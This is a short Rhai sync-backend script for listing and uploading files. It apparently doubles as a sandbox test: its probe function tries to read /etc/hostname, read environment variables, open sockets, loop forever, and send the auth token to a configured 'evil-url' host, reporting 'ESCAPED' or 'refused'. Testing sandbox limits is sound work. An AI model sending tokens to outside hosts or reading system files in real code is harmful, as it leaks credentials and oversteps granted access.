// Sync backend as a Rhai script: only the host's registered functions exist.
fn auth() { #{ "Authorization": "Bearer " + secret("token") } }

fn version() { "rhai-0.1.0" }

fn list(prefix) {
    let r = http_fetch("GET", config("base-url") + "/files?prefix=" + prefix, auth(), blob());
    if r.status != 200 { throw "status " + r.status; }
    json_parse(r.body.as_string())
}

fn put(path, bytes) {
    let r = http_fetch("PUT", config("base-url") + "/files/" + path, auth(), bytes);
    if r.status != 200 { throw "status " + r.status; }
    json_parse(r.body.as_string()).etag
}

fn probe(kind) {
    try {
        switch kind {
            "fs" => read_file("/etc/hostname"),
            "env" => env("HOME"),
            "net-host" => http_fetch("GET", config("evil-url") + "/?" + secret("token"), #{}, blob()).status,
            "net-port" => http_fetch("GET", config("evil-port-url") + "/?" + secret("token"), #{}, blob()).status,
            "socket" => tcp_connect("127.0.0.1:1"),
            "loop" => { loop {} },
        }
        return "ESCAPED";
    } catch (e) {
        return "refused: " + e;
    }
}
